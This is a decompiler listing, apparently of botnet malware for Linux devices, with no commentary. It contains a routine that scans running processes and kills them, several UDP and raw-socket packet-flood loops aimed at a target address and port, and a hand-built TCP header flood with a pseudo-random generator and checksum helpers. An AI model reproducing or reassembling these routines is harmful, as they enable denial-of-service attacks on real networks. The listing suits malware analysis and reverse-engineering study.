  (*(code *)PTR_FUN_00469320)(auStack_1018,0x200,PTR_LAB_00468b50 + 0xd50,puVar10,puVar10);
  (*(code *)PTR_FUN_00469268)(auStack_1018);
  (*(code *)PTR_FUN_00469320)(auStack_1018,0x200,PTR_LAB_00468b50 + 0xd90,puVar10,puVar10);
  (*(code *)PTR_FUN_00469268)(auStack_1018);
  (*(code *)PTR_FUN_00469320)(auStack_1018,0x200,PTR_LAB_00468b50 + 0xdf8,puVar10,puVar10,puVar10);
  (*(code *)PTR_FUN_00469268)(auStack_1018);
  local_1298[0] = *(int *)(PTR_00468b4c + 0x4018);
  local_1298[1] = *(undefined4 *)(PTR_00468b4c + 0x401c);
  local_1298[2] = *(undefined4 *)(PTR_00468b4c + 0x4020);
  local_1298[3] = *(undefined4 *)(PTR_00468b4c + 0x4024);
  while( true ) {
    iVar2 = *piVar8;
    piVar8 = piVar8 + 1;
    if (iVar2 == 0) break;
    (*(code *)PTR_FUN_00469320)
              (auStack_1018,0x200,PTR_LAB_00468b50 + 0xe60,PTR_00468b4c + 0x4240,iVar2,
               PTR_00468b4c + 0x4240,iVar2);
    (*(code *)PTR_FUN_00469268)(auStack_1018);
  }
  piVar9 = local_1298;
  piVar8 = (int *)(PTR_00468b4c + 0x4028);
  do {
    iVar2 = *piVar8;
    iVar5 = piVar8[1];
    iVar6 = piVar8[2];
    iVar7 = piVar8[3];
    piVar8 = piVar8 + 4;
    *piVar9 = iVar2;
    piVar9[1] = iVar5;
    piVar9[2] = iVar6;
    piVar9[3] = iVar7;
    piVar9 = piVar9 + 4;
  } while (piVar8 != (int *)(PTR_00468b4c + 0x4058));
  piVar12 = local_1298;
  *piVar9 = *piVar8;
  while( true ) {
    iVar2 = *piVar12;
    piVar12 = piVar12 + 1;
    if (iVar2 == 0) break;
    iVar2 = (*(code *)PTR_FUN_00468dd8)(iVar2,1);
    if (-1 < iVar2) {
      (*(code *)PTR_FUN_004691f0)(iVar2,0,0);
      (*(code *)PTR_FUN_00469150)(iVar2,PTR_LAB_00468b50 + 0xea8,6);
      (*(code *)PTR_FUN_00468d4c)(iVar2);
    }
  }
  iVar2 = 0;
  do {
    iVar5 = (*(code *)PTR_FUN_00468f90)(PTR_LAB_00468b50 + 0xa08);
    if (iVar5 != 0) {
      while (iVar6 = (*(code *)PTR_FUN_0046920c)(iVar5), iVar6 != 0) {
        if (((((byte)(*(char *)(iVar6 + 0xb) - 0x30U) < 10) &&
             (iVar6 = (*(code *)PTR_FUN_00468e14)(iVar6 + 0xb), 1 < iVar6)) &&
            (iVar7 = (*(code *)PTR_FUN_004692b8)(), iVar6 != iVar7)) &&
           ((iVar7 = (*(code *)PTR_FUN_00468fa0)(), iVar6 != iVar7 &&
            (iVar6 != *(int *)(PTR_00468b48 + -0x6b28))))) {
          (*(code *)PTR_FUN_00469320)(local_1298,0x40,PTR_LAB_00468b50 + 0xa30,iVar6);
          iVar7 = (*(code *)PTR_FUN_00469290)(local_1298,local_1218,0xff);
          if (0 < iVar7) {
            local_1218[iVar7] = '\0';
            iVar7 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x1410))(local_1218);
            if (iVar7 == 0) {
              (*(code *)PTR_FUN_00469320)(auStack_1258,0x40,PTR_LAB_00468b50 + 0xa10,iVar6);
              iVar7 = (*(code *)PTR_FUN_00468f90)(auStack_1258);
              if (iVar7 != 0) {
                while( true ) {
                  iVar4 = (*(code *)PTR_FUN_0046920c)(iVar7);
                  if (iVar4 == 0) break;
                  if (*(char *)(iVar4 + 0xb) != '.') {
                    (*(code *)PTR_FUN_00469320)
                              (auStack_1018,0x140,PTR_LAB_00468b50 + 0xa1c,auStack_1258,iVar4 + 0xb)
                    ;
                    iVar4 = (*(code *)PTR_FUN_00469290)(auStack_1018,auStack_1118,0xff);
                    if (0 < iVar4) {
                      auStack_1118[iVar4] = 0;
                    }
                  }
                }
                (*(code *)PTR_FUN_00468d84)(iVar7);
              }
              (*(code *)PTR_FUN_00469148)(iVar6,0x17);
              (*(code *)PTR_FUN_00469148)(iVar6,9);
              pcVar11 = local_1218;
              iVar6 = (*(code *)PTR_FUN_00469174)(pcVar11,0x2f);
              if (iVar6 != 0) {
                pcVar11 = (char *)(iVar6 + 1);
              }
              (*(code *)PTR_FUN_00469320)
                        (auStack_1018,0x200,PTR_LAB_00468b50 + 0xeb0,pcVar11,pcVar11);
              (*(code *)PTR_FUN_00469268)(auStack_1018);
              (*(code *)PTR_FUN_00469320)(auStack_1018,0x200,PTR_LAB_00468b50 + 0xef0,pcVar11);
              (*(code *)PTR_FUN_00469268)(auStack_1018);
              (*(code *)PTR_FUN_00469320)(auStack_1018,0x200,PTR_LAB_00468b50 + 0xf30,pcVar11);
              (*(code *)PTR_FUN_00469268)(auStack_1018);
              (*(code *)PTR_FUN_00469320)(auStack_1018,0x200,PTR_LAB_00468b50 + 0xf5c,pcVar11);
              (*(code *)PTR_FUN_00469268)(auStack_1018);
              (*(code *)PTR_FUN_00469320)(auStack_1018,0x200,PTR_LAB_00468b50 + 0xf80,pcVar11);
              (*(code *)PTR_FUN_00469268)(auStack_1018);
              (*(code *)PTR_FUN_00469320)(auStack_1018,0x200,PTR_LAB_00468b50 + 0xfb4,pcVar11);
              (*(code *)PTR_FUN_00469268)(auStack_1018);
              if (local_1218[0] != '\0') {
                iVar6 = (*(code *)PTR_FUN_0046908c)(local_1218,PTR_LAB_00468b50 + 0x1160,5);
                if (((iVar6 != 0) &&
                    (iVar6 = (*(code *)PTR_FUN_0046908c)(local_1218,PTR_LAB_00468b50 + 0x116c,6),
                    iVar6 != 0)) &&
                   ((iVar6 = (*(code *)PTR_FUN_0046908c)(local_1218,PTR_LAB_00468b50 + 0xfe8,5),
                    iVar6 != 0 &&
                    ((iVar6 = (*(code *)PTR_FUN_0046908c)(local_1218,PTR_LAB_00468b50 + 0xff0,4),
                     iVar6 != 0 &&
                     (iVar6 = (*(code *)PTR_FUN_0046908c)(local_1218,PTR_LAB_00468b50 + 0xff8,5),
                     iVar6 != 0)))))) {
                  (*(code *)PTR_FUN_00469078)(local_1218);
                  iVar6 = (*(code *)PTR_FUN_00468dd8)(local_1218,0x201);
                  if (-1 < iVar6) {
                    (*(code *)PTR_FUN_00468fc8)(auStack_1018,0,0x1000);
                    (*(code *)PTR_FUN_00469150)(iVar6,auStack_1018,0x1000);
                    (*(code *)PTR_FUN_00468d4c)(iVar6);
                  }
                  (*(code *)PTR_FUN_00469078)(local_1218);
                }
              }
              iVar6 = (*(code *)PTR_FUN_00469174)(local_1218,0x2f);
              if (iVar6 != 0) {
                (*(code *)PTR_FUN_00469320)(auStack_1118,0x100,PTR_LAB_00468b50 + 0x1000,iVar6 + 1);
                (*(code *)PTR_FUN_00469268)(auStack_1118);
              }
            }
          }
        }
      }
      (*(code *)PTR_FUN_00468d84)(iVar5);
    }
    iVar2 = iVar2 + 1;
    if (9 < iVar2) {
      (*(code *)PTR_FUN_00469268)(PTR_LAB_00468b50 + 0x1044);
      iVar2 = 0;
      (*(code *)PTR_FUN_00469268)(PTR_LAB_00468b50 + 0x10d4);
      (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x1600))();
    }
    (*(code *)PTR_FUN_004692c4)(500000);
  } while( true );
}

// ---- thunk_FUN_00401a28 @ 00402588 ----

void thunk_FUN_00401a28(void)

{
  (*(code *)PTR_FUN_0046904c)();
  return;
}

// ---- FUN_004025a4 @ 004025a4 ----

void FUN_004025a4(int param_1)

{
  ushort uVar1;
  undefined *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined4 *puVar5;
  ushort uVar6;
  undefined1 auStack_40 [40];
  
  iVar3 = (*(code *)PTR_FUN_004690c8)();
  puVar2 = PTR_FUN_00469260;
  if (iVar3 != 0) {
    uVar1 = *(ushort *)(param_1 + 0x48);
    if (uVar1 < 0x200) {
      uVar6 = 0x200;
    }
    else {
      uVar6 = 0x5c0;
      if (uVar1 < 0x5c1) {
        uVar6 = uVar1;
      }
    }
    *(int *)(PTR_00468b48 + -0x6a24) = iVar3;
    *(undefined2 *)(PTR_00468b48 + -0x6a20) = *(undefined2 *)(param_1 + 0x40);
    *(ushort *)(PTR_00468b48 + -0x6a1e) = uVar6;
    *(undefined4 *)(PTR_00468b4c + 0x4280) = 1;
    puVar4 = (undefined4 *)(*(code *)puVar2)(0x4000);
    if (puVar4 != (undefined4 *)0x0) {
      (*(code *)PTR_FUN_00469328)(auStack_40);
      (*(code *)PTR_FUN_00469098)(auStack_40,0x8000);
      iVar3 = 0;
      do {
        (*(code *)PTR_FUN_00469354)
                  ((int)puVar4 + iVar3,auStack_40,PTR_Elf32_Ehdr_00468b54 + 0x2750,0);
        iVar3 = iVar3 + 4;
      } while (iVar3 != 0x4000);
      (*(code *)PTR_FUN_0046937c)(auStack_40);
      iVar3 = 0;
      (*(code *)PTR_FUN_00469250)(*(undefined4 *)(param_1 + 0x44));
      *(undefined4 *)(PTR_00468b4c + 0x4280) = 0;
      puVar5 = puVar4;
      do {
        (*(code *)PTR_FUN_00468d5c)(*puVar5,0);
        iVar3 = iVar3 + 4;
        puVar5 = (undefined4 *)((int)puVar4 + iVar3);
      } while (iVar3 != 0x4000);
      (*(code *)PTR_FUN_00468d34)(puVar4);
    }
  }
  return;
}

// ---- FUN_00402750 @ 00402750 ----
undefined4 FUN_00402750(void)

{
  ushort uVar1;
  bool bVar2;
  undefined *puVar3;
  int iVar4;
  uint uVar5;
  undefined4 *puVar6;
  undefined4 uVar7;
  undefined1 uVar8;
  int *piVar9;
  undefined4 *puVar10;
  int iVar11;
  int iVar12;
  undefined4 local_40;
  int local_3c [4];
  undefined4 local_2c;
  undefined4 local_28;
  
  local_40 = 0x1000000;
  iVar11 = 0;
  piVar9 = local_3c;
  do {
    iVar4 = (*(code *)PTR_FUN_0046921c)(2,1,0x11);
    *piVar9 = iVar4;
    piVar9 = piVar9 + 1;
    if (iVar4 < 0) {
      iVar4 = 0;
      piVar9 = local_3c;
      while( true ) {
        bVar2 = iVar11 <= iVar4;
        iVar4 = iVar4 + 1;
        if (bVar2) break;
        (*(code *)PTR_FUN_00468d4c)(*piVar9);
        piVar9 = piVar9 + 1;
      }
      return 0;
    }
    (*(code *)PTR_FUN_004690f8)(iVar4,0xffff,0x1001,&local_40,4);
    uVar5 = (*(code *)PTR_FUN_00468d68)(iVar4,3,0);
    (*(code *)PTR_FUN_00468d68)(iVar4,4,uVar5 | 0x80);
    (*(code *)PTR_FUN_00468fc8)(&local_2c,0,0x10);
    local_28 = *(undefined4 *)(PTR_00468b48 + -0x6a24);
    local_2c._2_2_ = *(undefined2 *)(PTR_00468b48 + -0x6a20);
    local_2c._0_2_ = 2;
    iVar11 = iVar11 + 1;
    (*(code *)PTR_FUN_00469374)(iVar4,&local_2c,0x10);
    puVar3 = PTR_00468b48;
  } while (iVar11 != 4);
  puVar6 = (undefined4 *)
           (*(code *)PTR_FUN_004691d8)
                     (0,*(undefined2 *)(PTR_00468b48 + -0x6a1e),3,0x802,0xffffffff,0);
  if (puVar6 == (undefined4 *)0xffffffff) {
    piVar9 = local_3c;
    do {
      iVar11 = *piVar9;
      piVar9 = piVar9 + 1;
      (*(code *)PTR_FUN_00468d4c)(iVar11);
    } while (piVar9 != &local_2c);
  }
  else {
    uVar1 = *(ushort *)(puVar3 + -0x6a1e);
    iVar4 = (int)(uint)uVar1 >> 2;
    iVar11 = 0;
    puVar10 = puVar6;
    while( true ) {
      bVar2 = iVar4 <= iVar11;
      iVar11 = iVar11 + 1;
      if (bVar2) break;
      uVar7 = (*(code *)PTR_thunk_FUN_00411eb0_004690b0)();
      *puVar10 = uVar7;
      puVar10 = puVar10 + 1;
    }
    iVar11 = iVar4 * 4;
    puVar10 = puVar6 + iVar4;
    while( true ) {
      bVar2 = (int)(uint)uVar1 <= iVar11;
      iVar11 = iVar11 + 1;
      if (bVar2) break;
      uVar8 = (*(code *)PTR_thunk_FUN_00411eb0_004690b0)();
      *(undefined1 *)puVar10 = uVar8;
      puVar10 = (undefined4 *)((int)puVar10 + 1);
    }
    uVar5 = 0;
    while (*(int *)(PTR_00468b4c + 0x4280) != 0) {
      iVar11 = 0;
      do {
        iVar12 = local_3c[uVar5];
        iVar4 = 0;
        do {
          (*(code *)PTR_FUN_004691cc)(iVar12,puVar6,*(undefined2 *)(PTR_00468b48 + -0x6a1e),0x4000);
          iVar4 = iVar4 + 1;
        } while (iVar4 != 0x40);
        uVar5 = uVar5 + 1 & 3;
        iVar11 = iVar11 + 1;
      } while (iVar11 != 0x100);
    }
    (*(code *)PTR_FUN_00469314)(puVar6,*(undefined2 *)(PTR_00468b48 + -0x6a1e));
    piVar9 = local_3c;
    do {
      iVar11 = *piVar9;
      piVar9 = piVar9 + 1;
      (*(code *)PTR_FUN_00468d4c)(iVar11);
    } while (piVar9 != &local_2c);
  }
  return 0;
}

// ---- FUN_00402a50 @ 00402a50 ----

void FUN_00402a50(int param_1)

{
  undefined *puVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 *puVar4;
  short sVar5;
  undefined1 auStack_40 [40];
  
  iVar2 = (*(code *)PTR_FUN_004690c8)();
  if (iVar2 != 0) {
    *(int *)(PTR_00468b48 + -0x6a1c) = iVar2;
    puVar1 = PTR_FUN_00469260;
    sVar5 = *(short *)(param_1 + 0x40);
    if (sVar5 == 0) {
      sVar5 = 0x6987;
    }
    *(short *)(PTR_00468b48 + -0x6a18) = sVar5;
    *(undefined4 *)(PTR_00468b4c + 0x4284) = 1;
    puVar3 = (undefined4 *)(*(code *)puVar1)(0x4000);
    if (puVar3 != (undefined4 *)0x0) {
      (*(code *)PTR_FUN_00469328)(auStack_40);
      (*(code *)PTR_FUN_00469098)(auStack_40,0x8000);
      iVar2 = 0;
      do {
        (*(code *)PTR_FUN_00469354)
                  ((int)puVar3 + iVar2,auStack_40,PTR_Elf32_Ehdr_00468b54 + 0x2bd8,0);
        iVar2 = iVar2 + 4;
      } while (iVar2 != 0x4000);
      (*(code *)PTR_FUN_0046937c)(auStack_40);
      iVar2 = 0;
      (*(code *)PTR_FUN_00469250)(*(undefined4 *)(param_1 + 0x44));
      *(undefined4 *)(PTR_00468b4c + 0x4284) = 0;
      puVar4 = puVar3;
      do {
        (*(code *)PTR_FUN_00468d5c)(*puVar4,0);
        iVar2 = iVar2 + 4;
        puVar4 = (undefined4 *)((int)puVar3 + iVar2);
      } while (iVar2 != 0x4000);
      (*(code *)PTR_FUN_00468d34)(puVar3);
    }
  }
  return;
}

// ---- FUN_00402bd8 @ 00402bd8 ----

undefined4 FUN_00402bd8(void)

{
  bool bVar1;
  int iVar2;
  uint uVar3;
  undefined4 uVar4;
  undefined4 *puVar5;
  int *piVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  undefined4 local_50;
  undefined2 local_4c;
  undefined2 local_4a;
  undefined4 local_48;
  int local_3c [8];
  int iStack_1c;
  
  local_50 = 0x1000000;
  iVar8 = 0;
  piVar6 = local_3c;
  do {
    iVar2 = (*(code *)PTR_FUN_0046921c)(2,1,0x11);
    *piVar6 = iVar2;
    piVar6 = piVar6 + 1;
    if (iVar2 < 0) {
      iVar2 = 0;
      piVar6 = local_3c;
      while( true ) {
        bVar1 = iVar8 <= iVar2;
        iVar2 = iVar2 + 1;
        if (bVar1) break;
        (*(code *)PTR_FUN_00468d4c)(*piVar6);
        piVar6 = piVar6 + 1;
      }
      return 0;
    }
    (*(code *)PTR_FUN_004690f8)(iVar2,0xffff,0x1001,&local_50,4);
    uVar3 = (*(code *)PTR_FUN_00468d68)(iVar2,3,0);
    (*(code *)PTR_FUN_00468d68)(iVar2,4,uVar3 | 0x80);
    (*(code *)PTR_FUN_00468fc8)(&local_4c,0,0x10);
    local_48 = *(undefined4 *)(PTR_00468b48 + -0x6a1c);
    local_4a = *(undefined2 *)(PTR_00468b48 + -0x6a18);
    local_4c = 2;
    (*(code *)PTR_FUN_00469374)(iVar2,&local_4c,0x10);
    iVar8 = iVar8 + 1;
  } while (iVar8 != 8);
  iVar8 = (*(code *)PTR_FUN_004691d8)(0,0x500,3,0x802,0xffffffff,0);
  if (iVar8 == -1) {
    piVar6 = local_3c;
    do {
      iVar8 = *piVar6;
      piVar6 = piVar6 + 1;
      (*(code *)PTR_FUN_00468d4c)(iVar8);
    } while (piVar6 != &iStack_1c);
  }
  else {
    iVar2 = 0;
    do {
      uVar4 = (*(code *)PTR_thunk_FUN_00411eb0_004690b0)();
      puVar5 = (undefined4 *)(iVar8 + iVar2);
      iVar2 = iVar2 + 4;
      *puVar5 = uVar4;
      uVar3 = 0;
    } while (iVar2 != 0x500);
    while (*(int *)(PTR_00468b4c + 0x4284) != 0) {
      iVar2 = 0;
      do {
        iVar9 = local_3c[uVar3];
        iVar7 = 0;
        do {
          (*(code *)PTR_FUN_004691cc)(iVar9,iVar8,0x500,0x4000);
          iVar7 = iVar7 + 1;
        } while (iVar7 != 0x40);
        uVar3 = uVar3 + 1 & 7;
        iVar2 = iVar2 + 1;
      } while (iVar2 != 0x100);
    }
    (*(code *)PTR_FUN_00469314)(iVar8,0x500);
    piVar6 = local_3c;
    do {
      iVar8 = *piVar6;
      piVar6 = piVar6 + 1;
      (*(code *)PTR_FUN_00468d4c)(iVar8);
    } while (piVar6 != &iStack_1c);
  }
  return 0;
}

// ---- FUN_00402e8c @ 00402e8c ----

void FUN_00402e8c(int param_1)

{
  undefined *puVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 *puVar4;
  short sVar5;
  undefined1 auStack_40 [40];
  
  iVar2 = (*(code *)PTR_FUN_004690c8)();
  puVar1 = PTR_FUN_00469260;
  if (iVar2 != 0) {
    sVar5 = *(short *)(param_1 + 0x40);
    if (sVar5 == 0) {
      sVar5 = 0x50;
    }
    *(int *)(PTR_00468b48 + -0x6a14) = iVar2;
    *(short *)(PTR_00468b48 + -0x6a10) = sVar5;
    *(undefined4 *)(PTR_00468b4c + 0x4288) = 1;
    puVar3 = (undefined4 *)(*(code *)puVar1)(0x4000);
    if (puVar3 != (undefined4 *)0x0) {
      (*(code *)PTR_FUN_00469328)(auStack_40);
      (*(code *)PTR_FUN_00469098)(auStack_40,0x8000);
      iVar2 = 0;
      do {
        (*(code *)PTR_FUN_00469354)
                  ((int)puVar3 + iVar2,auStack_40,PTR_Elf32_Ehdr_00468b54 + 0x3014,0);
        iVar2 = iVar2 + 4;
      } while (iVar2 != 0x4000);
      (*(code *)PTR_FUN_0046937c)(auStack_40);
      iVar2 = 0;
      (*(code *)PTR_FUN_00469250)(*(undefined4 *)(param_1 + 0x44));
      *(undefined4 *)(PTR_00468b4c + 0x4288) = 0;
      puVar4 = puVar3;
      do {
        (*(code *)PTR_FUN_00468d5c)(*puVar4,0);
        iVar2 = iVar2 + 4;
        puVar4 = (undefined4 *)((int)puVar3 + iVar2);
      } while (iVar2 != 0x4000);
      (*(code *)PTR_FUN_00468d34)(puVar3);
    }
  }
  return;
}

// ---- FUN_00403014 @ 00403014 ----

undefined4 FUN_00403014(void)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  int iVar4;
  undefined2 local_20;
  undefined2 local_1e;
  undefined4 local_1c;
  
  (*(code *)PTR_FUN_00468fc8)(&local_20,0,0x10);
  local_1c = *(undefined4 *)(PTR_00468b48 + -0x6a14);
  local_1e = *(undefined2 *)(PTR_00468b48 + -0x6a10);
  local_20 = 2;
  while (iVar4 = 0, *(int *)(PTR_00468b4c + 0x4288) != 0) {
    iVar3 = 0;
    do {
      do {
        iVar1 = (*(code *)PTR_FUN_0046921c)(2,2,0);
        iVar3 = iVar3 + 1;
        if (-1 < iVar1) {
          uVar2 = (*(code *)PTR_FUN_00468d68)(iVar1,3,0);
          (*(code *)PTR_FUN_00468d68)(iVar1,4,uVar2 | 0x80);
          (*(code *)PTR_FUN_00469374)(iVar1,&local_20,0x10);
          (*(code *)PTR_FUN_00468d4c)(iVar1);
        }
      } while (iVar3 != 8);
      iVar4 = iVar4 + 1;
      iVar3 = 0;
    } while (iVar4 != 0x200);
  }
  return 0;
}

// ---- FUN_00403158 @ 00403158 ----

void FUN_00403158(uint *param_1)

{
  uint uVar1;
  uint uVar2;
  
  uVar2 = param_1[3];
  uVar1 = *param_1 ^ *param_1 << 0xb;
  *param_1 = param_1[1];
  param_1[1] = param_1[2];
  param_1[3] = uVar1 >> 8 ^ uVar2 >> 0x13 ^ uVar1 ^ uVar2;
  param_1[2] = uVar2;
  return;
}

// ---- FUN_00403198 @ 00403198 ----

int FUN_00403198(ushort *param_1,int param_2,int param_3)

{
  ushort uVar1;
  bool bVar2;
  
  bVar2 = param_2 < 2;
  while (!bVar2) {
    uVar1 = *param_1;
    param_2 = param_2 + -2;
    param_1 = param_1 + 1;
    param_3 = param_3 + (uint)uVar1;
    bVar2 = param_2 < 2;
  }
  if (param_2 != 0) {
    param_3 = param_3 + (uint)*(byte *)param_1;
  }
  return param_3;
}

// ---- FUN_004031d8 @ 004031d8 ----

uint FUN_004031d8(uint param_1)

{
  uint uVar1;
  
  uVar1 = (param_1 >> 0x10) + (param_1 & 0xffff);
  return ~(uVar1 + (uVar1 >> 0x10)) & 0xffff;
}

// ---- FUN_004031f8 @ 004031f8 ----

void FUN_004031f8(int param_1)

{
  undefined *puVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 *puVar4;
  undefined1 auStack_40 [40];
  
  iVar2 = (*(code *)PTR_FUN_004690c8)();
  puVar1 = PTR_FUN_00469260;
  if (iVar2 != 0) {
    *(int *)(PTR_00468b48 + -0x6a0c) = iVar2;
    *(undefined2 *)(PTR_00468b48 + -0x6a08) = *(undefined2 *)(param_1 + 0x40);
    *(undefined4 *)(PTR_00468b4c + 0x428c) = 1;
    puVar3 = (undefined4 *)(*(code *)puVar1)(0x4000);
    if (puVar3 != (undefined4 *)0x0) {
      (*(code *)PTR_FUN_00469328)(auStack_40);
      (*(code *)PTR_FUN_00469098)(auStack_40,0x8000);
      iVar2 = 0;
      puVar4 = puVar3;
      do {
        iVar2 = iVar2 + 1;
        (*(code *)PTR_FUN_00469354)(puVar4,auStack_40,PTR_Elf32_Ehdr_00468b54 + 0x337c,iVar2);
        puVar4 = puVar4 + 1;
      } while (iVar2 != 0x1000);
      (*(code *)PTR_FUN_0046937c)(auStack_40);
      iVar2 = 0;
      (*(code *)PTR_FUN_00469250)(*(undefined4 *)(param_1 + 0x44));
      *(undefined4 *)(PTR_00468b4c + 0x428c) = 0;
      puVar4 = puVar3;
      do {
        (*(code *)PTR_FUN_00468d5c)(*puVar4,0);
        iVar2 = iVar2 + 4;
        puVar4 = (undefined4 *)((int)puVar3 + iVar2);
      } while (iVar2 != 0x4000);
      (*(code *)PTR_FUN_00468d34)(puVar3);
    }
  }
  return;
}

// ---- FUN_0040337c @ 0040337c ----

undefined4 FUN_0040337c(uint param_1)

{
  ushort uVar1;
  bool bVar2;
  undefined *puVar3;
  int iVar4;
  uint uVar5;
  undefined4 uVar6;
  uint uVar7;
  uint uVar8;
  int *piVar9;
  int iVar10;
  code *pcVar11;
  code *pcVar12;
  uint uVar13;
  undefined4 local_b0;
  undefined4 local_ac;
  uint local_a8;
  uint local_a4;
  uint local_a0;
  uint local_9c;
  undefined2 local_98;
  ushort local_96;
  uint local_94;
  int local_88 [8];
  int local_68;
  undefined2 local_64;
  undefined2 local_62;
  undefined1 local_60;
  undefined1 local_5f;
  undefined2 local_5e;
  uint local_5c;
  undefined4 local_58;
  undefined2 local_54;
  ushort local_52;
  undefined4 local_50;
  ushort local_48;
  undefined2 uStack_46;
  undefined2 local_44;
  undefined1 local_40;
  undefined1 local_3f;
  undefined1 local_3e;
  undefined1 local_3d;
  undefined1 local_3c;
  undefined1 local_3b;
  undefined1 local_3a;
  undefined1 local_39;
  undefined1 local_38;
  undefined1 local_37;
  undefined1 local_36;
  undefined1 local_35;
  undefined1 local_34;
  undefined1 local_33;
  undefined1 local_32;
  undefined1 local_31;
  undefined1 local_30;
  undefined1 local_2f;
  undefined1 local_2e;
  undefined1 local_2d;
  
  local_a8 = (*(code *)PTR_FUN_00468f98)(0);
  local_a8 = local_a8 ^ param_1 ^ 0xdeadbeef;
  local_a4 = (*(code *)PTR_FUN_004692b8)();
  local_a4 = local_a4 ^ param_1 << 0x10;
  local_a0 = (*(code *)PTR_FUN_00468dbc)();
  local_a0 = local_a0 ^ param_1 ^ 0xcafebabe;
  local_9c = param_1 ^ local_a0 ^ local_a4 ^ 0x13371337;
  iVar10 = 0;
  piVar9 = local_88;
  do {
    iVar4 = (*(code *)PTR_FUN_0046921c)(2,3,6);
    *piVar9 = iVar4;
    piVar9 = piVar9 + 1;
    if (iVar4 < 0) {
      iVar4 = 0;
      piVar9 = local_88;
      while( true ) {
        bVar2 = iVar10 <= iVar4;
        iVar4 = iVar4 + 1;
        if (bVar2) break;
        (*(code *)PTR_FUN_00468d4c)(*piVar9);
        piVar9 = piVar9 + 1;
      }
      return 0;
    }
    local_b0 = 1;
    (*(code *)PTR_FUN_004690f8)(iVar4,0,3,&local_b0,4);
    local_ac = 0x1000000;
    (*(code *)PTR_FUN_004690f8)(iVar4,0xffff,0x1001,&local_ac,4);
    (*(code *)PTR_FUN_00468d68)(iVar4,4,0x80);
    iVar10 = iVar10 + 1;
  } while (iVar10 != 8);
  (*(code *)PTR_FUN_00468fc8)(&local_68,0,0x40);
  puVar3 = PTR_00468b48;
  local_48 = local_48 & 0xfff | 0xa002;
  local_58 = *(undefined4 *)(PTR_00468b48 + -0x6a0c);
  local_62 = 0x4000;
  local_5f = 6;
  local_60 = 0x40;
  _local_48 = CONCAT22(local_48,0xffff);
  local_40 = 2;
  local_3e = 5;
  local_3d = 0xb4;
  local_3a = 3;
  local_31 = 1;
  local_3c = 1;
  local_3b = 3;
  local_38 = 1;
  local_37 = 1;
  local_3f = 4;
  local_36 = 8;
  local_35 = 10;
  local_68 = 0x4500003c;
  local_39 = 8;
  local_34 = 0;
  local_33 = 0;
  local_32 = 0;
  local_30 = 0;
  local_2f = 0;
  local_2e = 0;
  local_2d = 0;
  (*(code *)PTR_FUN_00468fc8)(&local_98,0,0x10);
  local_94 = *(uint *)(puVar3 + -0x6a0c);
  uVar7 = local_94 & 0xffff;
  uVar8 = local_94 >> 0x10;
  uVar1 = *(ushort *)(PTR_00468b48 + -0x6a08);
  uVar13 = 0;
  local_98 = 2;
  while (piVar9 = local_88, *(int *)(PTR_00468b4c + 0x428c) != 0) {
    iVar10 = 0;
    do {
      pcVar11 = (code *)(PTR_Elf32_Ehdr_00468b54 + 0x3158);
      uVar5 = (*pcVar11)(&local_a8);
      local_50 = (*pcVar11)(&local_a8);
      local_64 = (undefined2)local_50;
      local_54 = (undefined2)uVar5;
      local_52 = uVar1;
      if (uVar1 == 0) {
        local_52 = (ushort)(uVar5 >> 0x10) | 1;
      }
      pcVar12 = (code *)(PTR_Elf32_Ehdr_00468b54 + 0x3198);
      local_5e = 0;
      local_5c = uVar5;
      uVar6 = (*pcVar12)(&local_68,0x14,0);
      pcVar11 = (code *)(PTR_Elf32_Ehdr_00468b54 + 0x31d8);
      iVar10 = iVar10 + 1;
      local_5e = (*pcVar11)(uVar6);
      local_44 = 0;
      uVar6 = (*pcVar12)(&local_54,0x28,(uVar5 >> 0x10) + uVar8 + uVar7 + 0x2e + (uVar5 & 0xffff));
      local_44 = (*pcVar11)(uVar6);
      local_96 = local_52;
      (*(code *)PTR_FUN_00469074)(local_88[uVar13],&local_68,0x3c,0x4000,&local_98,0x10);
      uVar13 = uVar13 + 1 & 7;
    } while (iVar10 != 0x80);
  }
  do {
    iVar10 = *piVar9;
    piVar9 = piVar9 + 1;
    (*(code *)PTR_FUN_00468d4c)(iVar10);
  } while (piVar9 != &local_68);
  return 0;
}

// ---- FUN_00403800 @ 00403800 ----

undefined4 FUN_00403800(void)

{
  return 0;
}

// ---- FUN_004038f8 @ 004038f8 ----

undefined4 FUN_004038f8(int param_1,uint param_2)

{
  undefined4 uVar1;
  
  uVar1 = 0x16;
  if (0x3fff < param_2) {
    *(uint *)(param_1 + 0x20) = param_2;
    uVar1 = 0;
  }
  return uVar1;
}

// ---- FUN_00403924 @ 00403924 ----

undefined4 FUN_00403924(undefined4 *param_1)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_FUN_004692bc)();
  param_1[8] = 0x200000 - iVar1;
  param_1[5] = iVar1;
  param_1[3] = 1;
  *param_1 = 0;
  param_1[1] = 0;
  param_1[2] = 0;
  param_1[4] = 0;
  param_1[7] = 0;
  param_1[6] = 0;
  return 0;
}

// ---- FUN_00403998 @ 00403998 ----

undefined4 FUN_00403998(int param_1,int param_2)

{
  uint uVar1;
  undefined4 uVar2;
  
  uVar1 = (*(code *)PTR_FUN_004692bc)();
  if (uVar1 == 0) {
    trap(0x1c00);
  }
  uVar1 = (((param_2 + uVar1) - 1) / uVar1) * uVar1;
  uVar2 = 0x16;
  if (uVar1 < *(uint *)(param_1 + 0x20)) {
    *(uint *)(param_1 + 0x14) = uVar1;
    uVar2 = 0;
  }
  return uVar2;
}

// ---- FUN_00403a24 @ 00403a24 ----

undefined4 FUN_00403a24(int param_1,undefined4 param_2)

{
  (*(code *)PTR_FUN_004692a4)(param_2,param_1 + 8,4);
  return 0;
}

// ---- FUN_00403a68 @ 00403a68 ----

undefined4 FUN_00403a68(int param_1,int *param_2)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  
  iVar1 = (*(code *)PTR_FUN_00469070)(*(undefined4 *)(param_1 + 4));
  iVar2 = (*(code *)PTR_FUN_00469038)(*(undefined4 *)(param_1 + 4));
  uVar3 = 0x16;
  if (iVar2 <= *param_2) {
    if (*param_2 <= iVar1) {
      (*(code *)PTR_FUN_004692a4)(param_1 + 8,param_2,4);
